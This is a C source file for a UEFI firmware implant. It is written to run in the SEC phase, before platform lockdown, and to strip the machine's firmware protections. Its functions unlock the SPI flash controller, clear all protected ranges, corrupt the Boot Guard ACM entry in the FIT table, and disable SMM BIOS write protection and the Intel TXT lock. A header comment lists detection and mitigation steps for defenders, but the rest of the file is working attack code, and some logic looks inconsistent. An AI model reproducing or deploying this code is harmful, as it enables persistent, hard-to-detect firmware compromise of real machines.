/*
 * SEC Phase Implant - Pre-Boot Firmware Control
 * 
 * PURPOSE: Execute BEFORE Intel PCH lockdown to reconfigure firmware protections
 * EXECUTION: Reset Vector → SEC Core → THIS CODE → PEI
 * TIMING: ~50-200ms after power-on (earliest possible execution)
 * PRIVILEGE: Full hardware access, no locks active yet
 * 
 * CAPABILITIES:
 * 1. Unlock SPI controller (FLOCKDN=0, WRSDIS=0)
 * 2. Reconfigure Protected Ranges (PR0-PR4) to exclude implant region
 * 3. Disable Intel Boot Guard (corrupt ACM in FIT table)
 * 4. Disable Intel TXT lock
 * 5. Clear SMM_BWP (SMM BIOS Write Protect)
 * 
 * DETECTION METHODS (for defenders):
 * - Physical SPI dump shows modified SEC volume
 * - CHIPSEC detects unlocked SPI at boot
 * - TPM PCR 0/1 measurements show firmware modification
 * - Boot Guard failure logs (if ACM corrupted)
 * 
 * MITIGATION (for defenders):
 * - Intel Boot Guard with production fuses
 * - Hardware WP# pin enabled on SPI flash
 * - Measured Boot with TPM attestation
 * - BIOS Guard runtime protection
 * 
 * AUTHOR: Tier-0 Offensive Firmware Research
 * LICENSE: Authorized security testing only
 */

#include <PiPei.h>
#include <Library/BaseLib.h>
#include <Library/IoLib.h>
#include <Library/PciLib.h>
#include <Library/DebugLib.h>

//
// Intel PCH SPI Controller Registers (SPIBAR)
// Base: 0xFED1F800 (Coffee Lake+) or read from RCBA
//
#define SPIBAR_BASE             0xFED1F800

// SPI Host Flash Status and Control Register
#define HSFSTS_CTL              (SPIBAR_BASE + 0x04)
#define   FLOCKDN               (1 << 15)  // Flash Lock-Down
#define   WRSDIS                (1 << 11)  // Write Status Disable
#define   FDV                   (1 << 14)  // Flash Descriptor Valid

// Flash Master Access Rights
#define FRAP                    (SPIBAR_BASE + 0x50)
#define   BMWAG                 0xFF00     // BIOS Master Write Access Grant
#define   BMRAG                 0x00FF     // BIOS Master Read Access Grant

// Protected Range Registers (PR0-PR4)
#define PR0                     (SPIBAR_BASE + 0x84)
#define PR1                     (SPIBAR_BASE + 0x88)
#define PR2                     (SPIBAR_BASE + 0x8C)
#define PR3                     (SPIBAR_BASE + 0x90)
#define PR4                     (SPIBAR_BASE + 0x94)
#define   PRx_WPE               (1 << 31)  // Write Protection Enable
#define   PRx_RPE               (1 << 30)  // Read Protection Enable

// BIOS Control Register (in LPC/eSPI config space)
#define PCI_LPC_BASE            0x1F
#define PCI_LPC_FUNC            0
#define R_LPC_BIOS_CNTL         0xDC
#define   B_BIOS_LOCK_ENABLE    (1 << 1)   // BIOS Lock Enable (BLE)
#define   B_SMM_BWP             (1 << 5)   // SMM BIOS Write Protect

//
// Intel MSR definitions
//
#define IA32_BIOS_SIGN_ID       0x8B
#define MSR_LT_LOCK_MEMORY      0x2E6      // Intel TXT lock
#define MSR_SMM_FEATURE_CONTROL 0x4E0

//
// FIT Table definitions
//
#define FIT_POINTER_ADDRESS     0xFFFFFFC0
#define FIT_TYPE_ACM            0x02       // Authenticated Code Module
#define FIT_TYPE_BIOS_STARTUP   0x07
#define FIT_TYPE_BIOS_POLICY    0x0C

#pragma pack(1)
typedef struct {
    UINT64  Address;
    UINT32  Size;           // [23:0] = size in bytes, [31:24] = reserved
    UINT16  Version;
    UINT8   Type;
    UINT8   ChecksumValid;  // C_V bit in bit 7
} FIT_ENTRY;
#pragma pack()

VOID
EFIAPI
UnlockSpiController(
    VOID
    )
{
    UINT32 HsfstsCtr;
    UINT32 Frap;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Unlocking SPI Controller\n"));
    
    //
    // Read current HSFSTS_CTL register
    //
    HsfstsCtr = MmioRead32(HSFSTS_CTL);
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] HSFSTS_CTL before: 0x%08X\n", HsfstsCtr));
    
    //
    // Check if already locked
    //
    if (HsfstsCtr & FLOCKDN) {
        DEBUG((DEBUG_ERROR, "[SEC-IMPLANT] CRITICAL: FLOCKDN already set! Too late!\n"));
        DEBUG((DEBUG_ERROR, "[SEC-IMPLANT] OEM lockdown code executed before us.\n"));
        return;
    }
    
    //
    // Clear FLOCKDN and WRSDIS bits to keep SPI unlocked
    // NOTE: Once FLOCKDN=1, it cannot be cleared until next reset
    //
    HsfstsCtr &= ~(FLOCKDN | WRSDIS);
    MmioWrite32(HSFSTS_CTL, HsfstsCtr);
    
    //
    // Verify unlock succeeded
    //
    HsfstsCtr = MmioRead32(HSFSTS_CTL);
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] HSFSTS_CTL after: 0x%08X\n", HsfstsCtr));
    
    if (HsfstsCtr & FLOCKDN) {
        DEBUG((DEBUG_ERROR, "[SEC-IMPLANT] Failed to clear FLOCKDN!\n"));
    } else {
        DEBUG((DEBUG_INFO, "[SEC-IMPLANT] SUCCESS: SPI controller unlocked\n"));
    }
    
    //
    // Configure Flash Master Access Rights (FRAP)
    // Grant full read/write access to BIOS master
    //
    Frap = MmioRead32(FRAP);
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] FRAP before: 0x%08X\n", Frap));
    
    Frap |= BMWAG | BMRAG;  // Set all write and read grant bits
    MmioWrite32(FRAP, Frap);
    
    Frap = MmioRead32(FRAP);
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] FRAP after: 0x%08X\n", Frap));
}

VOID
EFIAPI
ReconfigureProtectedRanges(
    VOID
    )
{
    UINT32 Pr0, Pr1, Pr2, Pr3, Pr4;
    UINT32 ImplantBase, ImplantLimit;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Reconfiguring Protected Ranges\n"));
    
    //
    // Assume our implant is in top 1MB of flash (0x1F00000-0x2000000)
    // This is typically BIOS region but we need write access
    //
    ImplantBase  = 0x1F00000 >> 12;  // Convert to 4KB blocks
    ImplantLimit = 0x2000000 >> 12;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Implant region: 0x%08X - 0x%08X\n", 
           ImplantBase << 12, ImplantLimit << 12));
    
    //
    // Read existing protected ranges
    //
    Pr0 = MmioRead32(PR0);
    Pr1 = MmioRead32(PR1);
    Pr2 = MmioRead32(PR2);
    Pr3 = MmioRead32(PR3);
    Pr4 = MmioRead32(PR4);
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] PR0: 0x%08X\n", Pr0));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] PR1: 0x%08X\n", Pr1));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] PR2: 0x%08X\n", Pr2));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] PR3: 0x%08X\n", Pr3));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] PR4: 0x%08X\n", Pr4));
    
    //
    // Strategy: Clear all protected ranges
    // OEM firmware typically sets these during DXE phase
    // By clearing them here in SEC, we prevent write protection
    //
    MmioWrite32(PR0, 0);
    MmioWrite32(PR1, 0);
    MmioWrite32(PR2, 0);
    MmioWrite32(PR3, 0);
    MmioWrite32(PR4, 0);
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Cleared all protected ranges\n"));
    
    //
    // Alternative strategy: Shrink PR0 to exclude our implant
    // Uncomment if you want to preserve some protection
    //
    /*
    if (Pr0 & PRx_WPE) {
        UINT32 Pr0Base  = Pr0 & 0x1FFF;
        UINT32 Pr0Limit = (Pr0 >> 16) & 0x1FFF;
        
        if (ImplantBase >= Pr0Base && ImplantBase <= Pr0Limit) {
            // Shrink PR0 to end before our implant
            Pr0Limit = ImplantBase - 1;
            Pr0 = (Pr0Limit << 16) | Pr0Base | PRx_WPE;
            MmioWrite32(PR0, Pr0);
            DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Shrank PR0 to exclude implant\n"));
        }
    }
    */
}

VOID
EFIAPI
DisableBootGuard(
    VOID
    )
{
    UINT64     *FitPointer;
    UINT64      FitAddress;
    FIT_ENTRY  *Fit;
    UINT32      EntryCount;
    UINT32      i;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Disabling Intel Boot Guard\n"));
    
    //
    // FIT pointer is at fixed address 0xFFFFFFC0 (16 bytes before 4GB)
    //
    FitPointer = (UINT64 *)FIT_POINTER_ADDRESS;
    FitAddress = *FitPointer & 0xFFFFFFFFULL;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] FIT pointer: 0x%016lX\n", *FitPointer));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] FIT address: 0x%08X\n", (UINT32)FitAddress));
    
    if (FitAddress == 0 || FitAddress == 0xFFFFFFFF) {
        DEBUG((DEBUG_WARN, "[SEC-IMPLANT] No FIT table found\n"));
        return;
    }
    
    //
    // Map FIT address (should already be in memory)
    //
    Fit = (FIT_ENTRY *)(UINTN)FitAddress;
    
    //
    // First entry is FIT header, size field contains entry count
    //
    EntryCount = (Fit[0].Size & 0xFFFFFF);
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] FIT entries: %u\n", EntryCount));
    
    if (EntryCount > 128) {
        DEBUG((DEBUG_ERROR, "[SEC-IMPLANT] Invalid FIT entry count\n"));
        return;
    }
    
    //
    // Find and neutralize ACM entry (Type = 0x02)
    //
    for (i = 1; i < EntryCount; i++) {
        if (Fit[i].Type == FIT_TYPE_ACM) {
            DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Found ACM entry at index %u\n", i));
            DEBUG((DEBUG_INFO, "[SEC-IMPLANT]   Address: 0x%016lX\n", Fit[i].Address));
            DEBUG((DEBUG_INFO, "[SEC-IMPLANT]   Size: 0x%06X\n", Fit[i].Size & 0xFFFFFF));
            
            //
            // Method 1: Change type to invalid (0xFF)
            //
            Fit[i].Type = 0xFF;
            
            //
            // Method 2: Zero out ACM address
            //
            Fit[i].Address = 0;
            
            //
            // Method 3: Corrupt ACM module signature
            // (Only if ACM is in writable region)
            //
            if (Fit[i].Address != 0 && Fit[i].Address < 0xFFFFFFFF) {
                UINT8 *AcmModule = (UINT8 *)(UINTN)Fit[i].Address;
                if (AcmModule != NULL) {
                    // Corrupt first 16 bytes (module header)
                    for (UINT32 j = 0; j < 16; j++) {
                        AcmModule[j] = 0;
                    }
                    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Corrupted ACM module\n"));
                }
            }
            
            DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Boot Guard ACM neutralized\n"));
            break;
        }
    }
}

VOID
EFIAPI
DisableSmmLock(
    VOID
    )
{
    UINT8 BiosCntl;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Disabling SMM BIOS Write Protect\n"));
    
    //
    // Read BIOS_CNTL register from LPC controller
    // PCI Bus 0, Device 0x1F, Function 0, Offset 0xDC
    //
    BiosCntl = PciRead8(PCI_LIB_ADDRESS(0, PCI_LPC_BASE, PCI_LPC_FUNC, R_LPC_BIOS_CNTL));
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] BIOS_CNTL before: 0x%02X\n", BiosCntl));
    
    //
    // Clear BIOS Lock Enable (BLE) and SMM BIOS Write Protect (SMM_BWP)
    //
    BiosCntl &= ~(B_BIOS_LOCK_ENABLE | B_SMM_BWP);
    
    PciWrite8(PCI_LIB_ADDRESS(0, PCI_LPC_BASE, PCI_LPC_FUNC, R_LPC_BIOS_CNTL), BiosCntl);
    
    BiosCntl = PciRead8(PCI_LIB_ADDRESS(0, PCI_LPC_BASE, PCI_LPC_FUNC, R_LPC_BIOS_CNTL));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] BIOS_CNTL after: 0x%02X\n", BiosCntl));
    
    if (BiosCntl & B_BIOS_LOCK_ENABLE) {
        DEBUG((DEBUG_ERROR, "[SEC-IMPLANT] Failed to clear BIOS Lock\n"));
    } else {
        DEBUG((DEBUG_INFO, "[SEC-IMPLANT] SMM lock disabled\n"));
    }
}

VOID
EFIAPI
DisableIntelTxt(
    VOID
    )
{
    UINT64 MsrValue;
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Disabling Intel TXT\n"));
    
    //
    // Clear TXT lock in MSR 0x2E6
    //
    MsrValue = AsmReadMsr64(MSR_LT_LOCK_MEMORY);
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] MSR_LT_LOCK_MEMORY before: 0x%016lX\n", MsrValue));
    
    MsrValue &= ~(1ULL << 0);  // Clear lock bit
    AsmWriteMsr64(MSR_LT_LOCK_MEMORY, MsrValue);
    
    MsrValue = AsmReadMsr64(MSR_LT_LOCK_MEMORY);
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] MSR_LT_LOCK_MEMORY after: 0x%016lX\n", MsrValue));
}

EFI_STATUS
EFIAPI
ImplantSecMain(
    IN       EFI_PEI_FILE_HANDLE  FileHandle,
    IN CONST EFI_PEI_SERVICES     **PeiServices
    )
{
    DEBUG((DEBUG_INFO, "\n"));
    DEBUG((DEBUG_INFO, "╔═══════════════════════════════════════════════════════════╗\n"));
    DEBUG((DEBUG_INFO, "║  SEC PHASE IMPLANT - TIER-0 FIRMWARE CONTROL             ║\n"));
    DEBUG((DEBUG_INFO, "║  Execution: Pre-PEI | Ring: -2 | Locks: NONE             ║\n"));
    DEBUG((DEBUG_INFO, "╚═══════════════════════════════════════════════════════════╝\n"));
    DEBUG((DEBUG_INFO, "\n"));
    
    //
    // CRITICAL: Execute these BEFORE any OEM lockdown code
    // Typical OEM lockdown happens in PEI or early DXE
    // We execute in SEC phase which is BEFORE PEI
    //
    
    // Step 1: Unlock SPI controller (FLOCKDN=0)
    UnlockSpiController();
    
    // Step 2: Clear/reconfigure protected ranges (PR0-PR4)
    ReconfigureProtectedRanges();
    
    // Step 3: Disable Intel Boot Guard (corrupt ACM)
    DisableBootGuard();
    
    // Step 4: Disable SMM BIOS Write Protect
    DisableSmmLock();
    
    // Step 5: Disable Intel TXT
    DisableIntelTxt();
    
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] ✓ Firmware control established\n"));
    DEBUG((DEBUG_INFO, "[SEC-IMPLANT] Continuing to PEI phase...\n\n"));
    
    return EFI_SUCCESS;
}
